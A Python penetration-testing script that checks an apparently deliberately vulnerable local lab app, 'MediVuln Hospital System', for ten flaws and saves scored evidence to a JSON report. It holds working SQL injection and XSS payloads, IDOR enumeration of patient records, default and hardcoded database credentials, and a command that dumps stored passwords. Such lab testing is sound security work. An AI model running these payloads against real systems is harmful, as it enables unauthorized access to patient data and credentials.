#!/usr/bin/env python3
"""
Comprehensive Security Testing Script
Tests all vulnerabilities and generates detailed evidence
"""

import requests
import json
import subprocess
import time
from datetime import datetime

# Configuration
BASE_URL = "http://localhost:5002"
session = requests.Session()

# Test results storage
results = {
    "timestamp": datetime.now().isoformat(),
    "tests": [],
    "summary": {
        "total": 0,
        "critical": 0,
        "high": 0,
        "medium": 0
    }
}

def log_test(name, severity, success, details):
    """Log test result"""
    result = {
        "name": name,
        "severity": severity,
        "success": success,
        "details": details,
        "timestamp": datetime.now().isoformat()
    }
    results["tests"].append(result)
    results["summary"]["total"] += 1
    if success:
        results["summary"][severity.lower()] += 1

    status = "✅ EXPLOITABLE" if success else "❌ FAILED"
    print(f"{status} [{severity}] {name}")
    if details:
        print(f"   → {details}")
    print()

print("="*80)
print("COMPREHENSIVE SECURITY TESTING - MediVuln Hospital System")
print("="*80)
print(f"Target: {BASE_URL}")
print(f"Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
print("="*80)
print()

# ============================================================================
# TEST 1: SQL Injection - Authentication Bypass
# ============================================================================
print("🔴 TEST 1: SQL Injection - Authentication Bypass")
print("-"*80)

try:
    payload = {
        "username": "admin' OR '1'='1'--",
        "password": "anything"
    }
    response = session.post(f"{BASE_URL}/login", data=payload, allow_redirects=False)

    # Check if we got redirected (302) or got a cookie
    if response.status_code == 302 or 'session' in session.cookies:
        log_test(
            "SQL Injection Authentication Bypass",
            "CRITICAL",
            True,
            f"Bypassed authentication with payload: {payload['username']}"
        )
    else:
        log_test("SQL Injection Authentication Bypass", "CRITICAL", False,
                f"Status: {response.status_code}")
except Exception as e:
    log_test("SQL Injection Authentication Bypass", "CRITICAL", False, str(e))

# ============================================================================
# TEST 2: Legitimate Login (for comparison)
# ============================================================================
print("🟢 TEST 2: Legitimate Login Test")
print("-"*80)

try:
    legitimate_session = requests.Session()
    payload = {"username": "admin", "password": "admin"}
    response = legitimate_session.post(f"{BASE_URL}/login", data=payload,
                                      allow_redirects=False)

    if response.status_code == 302:
        log_test(
            "Legitimate Login with Default Credentials",
            "HIGH",
            True,
            "Default credentials work: admin/admin"
        )
except Exception as e:
    log_test("Legitimate Login", "HIGH", False, str(e))

# ============================================================================
# TEST 3: IDOR - Insecure Direct Object Reference
# ============================================================================
print("🔴 TEST 3: IDOR - Accessing Patient Records")
print("-"*80)

try:
    # Try to access patient records without proper authorization
    accessed_patients = []
    for patient_id in [1, 2, 5, 10, 15, 25]:
        response = session.get(f"{BASE_URL}/patient/{patient_id}")
        if response.status_code == 200 and 'CNP' in response.text:
            accessed_patients.append(patient_id)

    if len(accessed_patients) >= 3:
        log_test(
            "IDOR - Unauthorized Patient Record Access",
            "HIGH",
            True,
            f"Accessed {len(accessed_patients)} patient records: {accessed_patients}"
        )
    else:
        log_test("IDOR Vulnerability", "HIGH", False,
                f"Only accessed {len(accessed_patients)} records")
except Exception as e:
    log_test("IDOR Vulnerability", "HIGH", False, str(e))

# ============================================================================
# TEST 4: API Without Authentication
# ============================================================================
print("🔴 TEST 4: API Access Without Authentication")
print("-"*80)

try:
    # Create a new session without authentication
    unauth_session = requests.Session()
    response = unauth_session.get(f"{BASE_URL}/api/patients")

    if response.status_code == 200:
        data = response.json()
        patient_count = len(data.get('patients', []))

        if patient_count > 0:
            # Check if SSN data is exposed
            sample_patient = data['patients'][0] if patient_count > 0 else None
            has_ssn = 'ssn' in sample_patient if sample_patient else False

            log_test(
                "Unauthenticated API Access",
                "CRITICAL",
                True,
                f"Exposed {patient_count} patient records via API. SSN exposed: {has_ssn}"
            )
        else:
            log_test("Unauthenticated API Access", "CRITICAL", False,
                    "API accessible but no data")
    else:
        log_test("Unauthenticated API Access", "CRITICAL", False,
                f"Status: {response.status_code}")
except Exception as e:
    log_test("Unauthenticated API Access", "CRITICAL", False, str(e))

# ============================================================================
# TEST 5: SQL Injection in Search
# ============================================================================
print("🔴 TEST 5: SQL Injection in Search Functionality")
print("-"*80)

try:
    payload = "' OR '1'='1"
    response = session.get(f"{BASE_URL}/search", params={"q": payload})

    if response.status_code == 200 and ('patient' in response.text.lower() or
                                        'result' in response.text.lower()):
        log_test(
            "SQL Injection in Search",
            "CRITICAL",
            True,
            f"Search vulnerable to SQL injection with payload: {payload}"
        )
    else:
        log_test("SQL Injection in Search", "CRITICAL", False,
                f"Status: {response.status_code}")
except Exception as e:
    log_test("SQL Injection in Search", "CRITICAL", False, str(e))

# ============================================================================
# TEST 6: Reflected XSS
# ============================================================================
print("🟡 TEST 6: Reflected XSS in Search")
print("-"*80)

try:
    xss_payload = "<script>alert('XSS')</script>"
    response = session.get(f"{BASE_URL}/search", params={"q": xss_payload})

    if response.status_code == 200 and xss_payload in response.text:
        log_test(
            "Reflected XSS",
            "MEDIUM",
            True,
            "XSS payload reflected without sanitization"
        )
    else:
        log_test("Reflected XSS", "MEDIUM", False, "XSS payload sanitized")
except Exception as e:
    log_test("Reflected XSS", "MEDIUM", False, str(e))

# ============================================================================
# TEST 7: Container Running as Root
# ============================================================================
print("🔴 TEST 7: Container Security - Running as Root")
print("-"*80)

try:
    result = subprocess.run(
        ["docker", "exec", "medivuln_web", "whoami"],
        capture_output=True, text=True, timeout=10
    )

    if result.returncode == 0 and result.stdout.strip() == "root":
        log_test(
            "Container Running as Root",
            "CRITICAL",
            True,
            "Container runs as root user (UID 0)"
        )
    else:
        log_test("Container Running as Root", "CRITICAL", False,
                f"User: {result.stdout.strip()}")
except Exception as e:
    log_test("Container Running as Root", "CRITICAL", False, str(e))

# ============================================================================
# TEST 8: Exposed Database Port
# ============================================================================
print("🔴 TEST 8: Exposed Database Port")
print("-"*80)

try:
    result = subprocess.run(
        ["mysql", "-h", "localhost", "-P", "3307", "-u", "hospital_admin",
         "-pHospital123!", "-e", "SELECT COUNT(*) FROM hospital_db.patients;"],
        capture_output=True, text=True, timeout=10
    )

    if result.returncode == 0:
        log_test(
            "Exposed MySQL Database Port",
            "CRITICAL",
            True,
            "Database accessible from host on port 3307 with known credentials"
        )
    else:
        log_test("Exposed MySQL Database Port", "CRITICAL", False,
                "Database not accessible")
except Exception as e:
    log_test("Exposed MySQL Database Port", "CRITICAL", False, str(e))

# ============================================================================
# TEST 9: Hardcoded Credentials in Code
# ============================================================================
print("🔴 TEST 9: Hardcoded Credentials")
print("-"*80)

try:
    result = subprocess.run(
        ["docker", "inspect", "medivuln_web"],
        capture_output=True, text=True, timeout=10
    )

    if result.returncode == 0:
        config = json.loads(result.stdout)
        env_vars = config[0].get('Config', {}).get('Env', [])

        secrets_found = []
        for env in env_vars:
            if 'PASSWORD' in env or 'SECRET' in env:
                secrets_found.append(env)

        if secrets_found:
            log_test(
                "Hardcoded Secrets in Environment",
                "HIGH",
                True,
                f"Found {len(secrets_found)} secret(s) in environment variables"
            )
        else:
            log_test("Hardcoded Secrets", "HIGH", False, "No secrets found")
    else:
        log_test("Hardcoded Secrets", "HIGH", False, "Could not inspect container")
except Exception as e:
    log_test("Hardcoded Secrets", "HIGH", False, str(e))

# ============================================================================
# TEST 10: Plaintext Password Storage
# ============================================================================
print("🔴 TEST 10: Plaintext Password Storage")
print("-"*80)

try:
    result = subprocess.run(
        ["docker", "exec", "medivuln_web", "python3", "-c",
         "from app import create_app; from app.models import User, db; "
         "app = create_app(); "
         "with app.app_context(): "
         "    u = User.query.first(); "
         "    print(f'{u.username}:{u.password}')"],
        capture_output=True, text=True, timeout=10
    )

    if result.returncode == 0 and ':' in result.stdout:
        log_test(
            "Plaintext Password Storage",
            "CRITICAL",
            True,
            f"Passwords stored in plaintext: {result.stdout.strip()}"
        )
    else:
        log_test("Plaintext Password Storage", "CRITICAL", False,
                "Could not verify password storage")
except Exception as e:
    log_test("Plaintext Password Storage", "CRITICAL", False, str(e))

# ============================================================================
# SUMMARY
# ============================================================================
print("="*80)
print("TEST SUMMARY")
print("="*80)
print(f"Total Tests: {results['summary']['total']}")
print(f"🔴 CRITICAL: {results['summary']['critical']}")
print(f"🟠 HIGH: {results['summary']['high']}")
print(f"🟡 MEDIUM: {results['summary']['medium']}")
print("="*80)

# Calculate risk score
risk_score = (results['summary']['critical'] * 10 +
              results['summary']['high'] * 5 +
              results['summary']['medium'] * 2)
print(f"\n🎯 Risk Score: {risk_score}/100")

if risk_score >= 50:
    print("⚠️  CRITICAL RISK - Immediate remediation required!")
elif risk_score >= 30:
    print("⚠️  HIGH RISK - Urgent attention needed")
else:
    print("✓ MODERATE RISK")

# Save results to file
output_file = "evidence/test_results.json"
with open(output_file, 'w') as f:
    json.dump(results, f, indent=2)

print(f"\n📄 Detailed results saved to: {output_file}")
print(f"⏰ Completed: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
